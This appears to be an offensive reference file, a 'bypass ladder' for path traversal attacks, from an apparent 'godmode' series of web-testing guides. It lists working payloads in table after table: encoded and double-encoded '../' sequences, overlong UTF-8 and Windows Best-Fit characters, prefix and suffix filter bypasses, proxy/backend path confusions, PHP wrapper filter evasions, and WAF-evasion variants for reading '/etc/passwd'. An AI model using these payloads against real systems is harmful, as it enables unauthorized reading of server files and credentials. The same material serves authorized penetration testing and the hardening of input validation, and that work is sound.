# Path Traversal Bypass Ladder — `godmode-path-traversal`

Climb one rung at a time; each rung names the defence it defeats. Authorized testing only.

---

## 1. Literal `../` blocked

| Rung | Payload | Defeats |
|---|---|---|
| 1 | `/etc/hostname` | filter only blocks relative sequences; absolute paths accepted |
| 2 | `....//`, `..././`, `....\/` | single-pass removal of `../` (PortSwigger Academy lab class) |
| 3 | `..%2f`, `%2e%2e%2f`, `%2e%2e/` | filter on the raw string, decode afterwards |
| 4 | `..%252f`, `%252e%252e%252f` | one decode before the filter, a second decode before the file API |
| 5 | `..%c0%af`, `..%ef%bc%8f` | decoders that accept overlong UTF-8 or normalize fullwidth `／` (U+FF0F) to `/` |
| 6 | `..\`, `..%5c` | filter only knows `/` on a Windows or mixed backend |
| 7 | `..／`, `..¥`, `..₩` | Windows ANSI Best-Fit (WorstFit): fullwidth solidus, yen (cp932) and won (cp949) become separators |

## 2. Required prefix or suffix

| Defence | Bypass |
|---|---|
| must start with `/var/www/images/` | `/var/www/images/../../../etc/hostname` |
| must end with `.png` | `../../etc/hostname%00.png` (legacy runtimes), `?.png`, `#.png` (URL-parsed sinks), `/./.png` for some joiners |
| extension appended by code (`$lang.'.php'`) | `php://filter/.../resource=../config` (the `.php` lands on a real file), path truncation on very old PHP |
| must contain `images` | `../images/../../../etc/hostname` |

## 3. Canonicalize-then-check done wrong

- Check runs before URL decoding: double encoding (rung 4).
- Check uses `startsWith(base)` without a trailing separator: `/srv/app/files_evil/` passes for base `/srv/app/files`.
- Check resolves `..` but not symlinks: write or upload a symlink, then traverse through it.
- Check on Unicode string, file API on bytes: NFKC or Best-Fit converts after the check (WorstFit, Barnett "Lost in Translation").

## 4. Proxy and backend disagree

| Front | Back | Payload |
|---|---|---|
| any proxy | Tomcat / Spring | `..;/` and `;param` segments: `/public/..;/admin` |
| nginx `location /x` + `alias /dir/;` | nginx file system | `/x../` reads the parent of `/dir/` |
| nginx `location /api` + `proxy_pass http://b/v1/;` | backend | `/api../` reaches the backend root |
| Apache `RewriteRule` with backreference | Apache file mapping | encoded `%3F` truncates the substitution (pre-2.4.60) |
| CDN path normalization | origin | encoded slashes `%2F` kept by CDN, decoded by origin (also see `godmode-web-cache-poisoning` for cache-key confusion) |

## 5. PHP wrapper filters

| Defence | Bypass |
|---|---|
| block `php://filter` lowercase | `PHP://FILTER`, `pHp://filter` |
| block `base64-encode` | `string.rot13`, `convert.iconv.utf-8.utf-16le`, `convert.quoted-printable-encode` |
| block `php://` entirely | other wrappers if enabled: `zip://`, `phar://`, `compress.zlib://` |
| length limit on parameter | POST body, or lightyear's smaller chains |
| `allow_url_include=Off` | `php://filter` chains still work for include (they use `php://temp`, not a URL wrapper) |

## 6. WAF signatures on `/etc/passwd`

- Target other benign files: `/etc/hostname`, `/proc/self/cmdline`, the application's own files.
- Break the signature with redundant segments: `/etc/./passwd`, `/etc//passwd` (the OS resolves both).
- Change the sink: segment form instead of query, JSON body instead of form.
- See `godmode-waf-bypass` for transport-level evasion (chunking, content-type confusion).
